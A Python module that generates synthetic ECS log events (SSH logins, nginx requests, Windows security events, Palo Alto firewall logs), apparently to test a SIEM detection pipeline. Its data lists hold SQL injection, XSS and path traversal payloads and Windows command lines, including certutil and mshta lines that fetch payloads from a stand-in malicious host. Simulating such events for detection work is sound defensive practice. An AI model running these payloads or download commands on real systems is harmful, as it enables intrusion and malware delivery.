"""
Event factories - build ECS-compliant JSON dicts for each log source.

All events include:
  - log_source           : routing key consumed by Logstash 00-input
  - @timestamp           : ISO-8601 UTC
  - event.*, source.*    : ECS fields the pipeline expects
"""

from __future__ import annotations

import random
import uuid
from datetime import datetime, timezone
from typing import Any, Dict

from faker import Faker

from .threat_ips import random_legit_ip, random_threat_ip

fake = Faker()

# Realistic username pools
COMMON_USERS = [
    "admin", "root", "user", "test", "guest", "oracle", "postgres",
    "ubuntu", "ec2-user", "centos", "deploy", "git", "jenkins",
]
LEGIT_USERS = [
    "asmaa.benali", "marc.dubois", "sophie.martin", "alex.chen",
    "priya.sharma", "carlos.silva", "elena.kovac", "yuki.tanaka",
]
HOSTNAMES = ["web-prod-01", "web-prod-02", "db-prod-01", "app-staging-01",
             "bastion-01", "k8s-worker-01", "k8s-worker-02"]

SCANNER_UAS = [
    "sqlmap/1.7.2#stable (https://sqlmap.org)",
    "Mozilla/5.0 (Nikto/2.5.0)",
    "Nmap Scripting Engine; https://nmap.org/book/nse.html",
    "WPScan v3.8.22 (https://wpscan.com/wordpress-security-scanner)",
    "masscan/1.3.2",
    "Mozilla/5.0 (compatible; Nuclei - Open-source project)",
]

LEGIT_UAS = [
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:124.0) Gecko/20100101 Firefox/124.0",
]

SQLI_PAYLOADS = [
    "id=1' OR '1'='1",
    "id=1 UNION SELECT username,password FROM users--",
    "search=admin'--",
    "user=' OR 1=1--",
    "id=1 AND SLEEP(5)",
    "q=' UNION SELECT NULL,table_name FROM information_schema.tables--",
]

XSS_PAYLOADS = [
    "q=<script>alert(document.cookie)</script>",
    "name=<img src=x onerror=alert(1)>",
    "msg=javascript:alert('xss')",
    "ref=<svg/onload=alert(1)>",
]

TRAVERSAL_PAYLOADS = [
    "file=../../../../etc/passwd",
    "page=..%2f..%2f..%2fwindows%2fsystem32%2fconfig%2fsam",
    "doc=....//....//etc/shadow",
]

LEGIT_PATHS = [
    "/", "/index.html", "/about", "/products", "/api/v1/users",
    "/api/v1/orders", "/static/css/main.css", "/static/js/app.js",
    "/favicon.ico", "/health", "/login", "/dashboard",
]


def _iso(ts: datetime) -> str:
    return ts.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


# -----------------------------------------------------------------------------
# Auth (SSH)
# -----------------------------------------------------------------------------

def auth_event(ts: datetime, *, success: bool, attacker: bool = False,
               source: tuple[str, str, str] | None = None,
               username: str | None = None) -> Dict[str, Any]:
    if source is None:
        source = random_threat_ip() if attacker else random_legit_ip()
    ip, country, iso = source
    user = username or (random.choice(COMMON_USERS) if attacker else random.choice(LEGIT_USERS))
    host = random.choice(HOSTNAMES)
    pid = random.randint(1000, 99999)
    port = random.randint(30000, 65000)

    event: Dict[str, Any] = {
        "log_source": "auth_ssh",
        "@timestamp": _iso(ts),
        "event": {
            "created": _iso(ts),
            "outcome": "success" if success else "failure",
            "action": "ssh-login" if success else "ssh-login-failed",
            "id": str(uuid.uuid4()),
        },
        "user": {"name": user},
        "source": {
            "ip": ip,
            "port": port,
            "geo": {
                "country_name": country,
                "country_iso_code": iso,
            },
        },
        "host": {"hostname": host, "name": host},
        "process": {"name": "sshd", "pid": pid},
        "network": {"protocol": "ssh"},
        "message": (
            f"{ts.strftime('%b %d %H:%M:%S')} {host} sshd[{pid}]: "
            f"{'Accepted' if success else 'Failed'} password for "
            f"{'invalid user ' if not success and user in COMMON_USERS else ''}{user} "
            f"from {ip} port {port} ssh2"
        ),
    }
    return event


# -----------------------------------------------------------------------------
# Nginx
# -----------------------------------------------------------------------------

def nginx_event(ts: datetime, *, attack_type: str | None = None,
                source: tuple[str, str, str] | None = None) -> Dict[str, Any]:
    if source is None:
        source = random_threat_ip() if attack_type else random_legit_ip()
    ip, country, iso = source

    method = "GET"
    status = 200
    referrer = "-"
    bytes_sent = random.randint(200, 50000)

    if attack_type == "sqli":
        path = "/products"
        query = random.choice(SQLI_PAYLOADS)
        url = f"{path}?{query}"
        ua = random.choice(SCANNER_UAS)
        status = random.choice([200, 500, 403])
    elif attack_type == "xss":
        path = "/search"
        query = random.choice(XSS_PAYLOADS)
        url = f"{path}?{query}"
        ua = random.choice(SCANNER_UAS)
        status = random.choice([200, 400])
    elif attack_type == "traversal":
        path = "/download"
        query = random.choice(TRAVERSAL_PAYLOADS)
        url = f"{path}?{query}"
        ua = random.choice(SCANNER_UAS)
        status = random.choice([403, 404, 200])
    elif attack_type == "scan":
        scan_paths = ["/admin", "/wp-admin", "/.env", "/phpmyadmin",
                      "/.git/config", "/api/v1/swagger", "/wp-login.php"]
        path = random.choice(scan_paths)
        url = path
        query = None
        ua = random.choice(SCANNER_UAS)
        status = random.choice([404, 403, 401])
        bytes_sent = random.randint(150, 800)
    else:
        path = random.choice(LEGIT_PATHS)
        url = path
        query = None
        ua = random.choice(LEGIT_UAS)
        status = 200 if random.random() > 0.05 else random.choice([301, 304, 404])

    event = {
        "log_source": "nginx_access",
        "@timestamp": _iso(ts),
        "event": {
            "created": _iso(ts),
            "id": str(uuid.uuid4()),
        },
        "source": {
            "ip": ip,
            "geo": {"country_name": country, "country_iso_code": iso},
        },
        "url": {"original": url, "path": path},
        "http": {
            "request": {"method": method, "referrer": referrer},
            "response": {
                "status_code": status,
                "body": {"bytes": bytes_sent},
            },
            "version": "1.1",
        },
        "user_agent": {"original": ua},
    }
    if query:
        event["url"]["query"] = query
    return event


# -----------------------------------------------------------------------------
# Windows Events
# -----------------------------------------------------------------------------

WIN_PROCESSES_LEGIT = ["explorer.exe", "outlook.exe", "chrome.exe",
                       "code.exe", "teams.exe", "winword.exe"]
WIN_PROCESSES_SUSPICIOUS = [
    ("powershell.exe",
     "powershell.exe -ExecutionPolicy Bypass -EncodedCommand SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0"),
    ("cmd.exe", "cmd.exe /c whoami /priv && net user"),
    ("rundll32.exe", "rundll32.exe javascript:\\\\..\\\\mshtml.dll,RunHTMLApplication"),
    ("mshta.exe", "mshta.exe http://malicious.example/payload.hta"),
    ("certutil.exe", "certutil.exe -urlcache -split -f http://malicious.example/x.exe x.exe"),
]


def windows_event(ts: datetime, *, event_id: str,
                  source: tuple[str, str, str] | None = None,
                  username: str | None = None) -> Dict[str, Any]:
    host = random.choice(HOSTNAMES) + "-win"
    user = username or random.choice(LEGIT_USERS)

    base = {
        "log_source": "windows_events",
        "@timestamp": _iso(ts),
        "event": {"created": _iso(ts), "id": str(uuid.uuid4())},
        "host": {"hostname": host, "name": host, "os": {"family": "windows"}},
        "winlog": {
            "event_id": event_id,
            "channel": "Security",
            "computer_name": host,
            "provider_name": "Microsoft-Windows-Security-Auditing",
        },
        "user": {"name": user, "domain": "CORP"},
    }

    if event_id == "4625":  # Failed logon
        if source is None:
            source = random_threat_ip()
        ip, country, iso = source
        base["source"] = {
            "ip": ip,
            "port": random.randint(30000, 65000),
            "geo": {"country_name": country, "country_iso_code": iso},
        }
        base["winlog"]["event_data"] = {
            "TargetUserName": user,
            "LogonType": "3",
            "FailureReason": "%%2313",
            "Status": "0xC000006D",
            "SubStatus": "0xC0000064",
            "IpAddress": ip,
        }
        base["message"] = f"An account failed to log on. Account: {user}"
    elif event_id == "4624":
        base["source"] = {"ip": "192.168.1." + str(random.randint(10, 250))}
        base["winlog"]["event_data"] = {"TargetUserName": user, "LogonType": "2"}
        base["message"] = f"An account was successfully logged on. Account: {user}"
    elif event_id == "4688":
        proc_name, cmdline = random.choice(WIN_PROCESSES_SUSPICIOUS) if random.random() < 0.3 \
            else (random.choice(WIN_PROCESSES_LEGIT),
                  f"C:\\Windows\\System32\\{random.choice(WIN_PROCESSES_LEGIT)}")
        base["process"] = {
            "name": proc_name,
            "executable": f"C:\\Windows\\System32\\{proc_name}",
            "command_line": cmdline,
            "pid": random.randint(1000, 99999),
            "parent": {"name": "explorer.exe"},
        }
        base["winlog"]["event_data"] = {"NewProcessName": proc_name, "CommandLine": cmdline}
        base["message"] = f"A new process has been created. Process: {proc_name}"
    elif event_id == "4720":
        new_user = fake.user_name()
        base["winlog"]["event_data"] = {
            "TargetUserName": new_user,
            "SubjectUserName": user,
        }
        base["message"] = f"A user account was created. New account: {new_user}"
    elif event_id == "4648":
        base["winlog"]["event_data"] = {"TargetUserName": "Administrator"}
        base["message"] = "A logon was attempted using explicit credentials."
    elif event_id == "4672":
        base["winlog"]["event_data"] = {"SubjectUserName": user}
        base["message"] = "Special privileges assigned to new logon."
    return base


# -----------------------------------------------------------------------------
# Palo Alto
# -----------------------------------------------------------------------------

PANW_APPS = ["ssl", "web-browsing", "dns", "ssh", "smtp", "ftp",
             "ms-rdp", "ms-ds-smb", "ldap", "tor", "bittorrent"]
PANW_RULES = ["allow-web", "allow-dns", "block-tor", "block-bittorrent",
              "deny-inbound-from-untrust", "ips-inspection"]


def paloalto_event(ts: datetime, *, threat: bool = False,
                   source: tuple[str, str, str] | None = None) -> Dict[str, Any]:
    if source is None:
        source = random_threat_ip() if threat else random_legit_ip()
    ip, country, iso = source
    dst_ip = f"10.0.{random.randint(0, 255)}.{random.randint(1, 254)}"
    src_port = random.randint(1024, 65000)
    dst_port = random.choice([22, 80, 443, 3389, 445, 53])
    app = random.choice(PANW_APPS)

    if threat:
        action = "drop"
        subtype = random.choice(["vulnerability", "spyware"])
        rule = "ips-inspection"
    else:
        action = "allow"
        subtype = "end"
        rule = random.choice(PANW_RULES[:3])

    return {
        "log_source": "paloalto",
        "@timestamp": _iso(ts),
        "event": {
            "created": _iso(ts),
            "id": str(uuid.uuid4()),
        },
        "subtype": subtype,
        "action": action,
        "source": {
            "ip": ip,
            "port": src_port,
            "geo": {"country_name": country, "country_iso_code": iso},
        },
        "destination": {"ip": dst_ip, "port": dst_port},
        "network": {
            "application": app,
            "transport": random.choice(["tcp", "udp"]),
            "bytes": random.randint(100, 1000000),
        },
        "rule": {"name": rule},
        "observer": {
            "vendor": "Palo Alto Networks",
            "product": "PAN-OS",
            "type": "firewall",
        },
    }
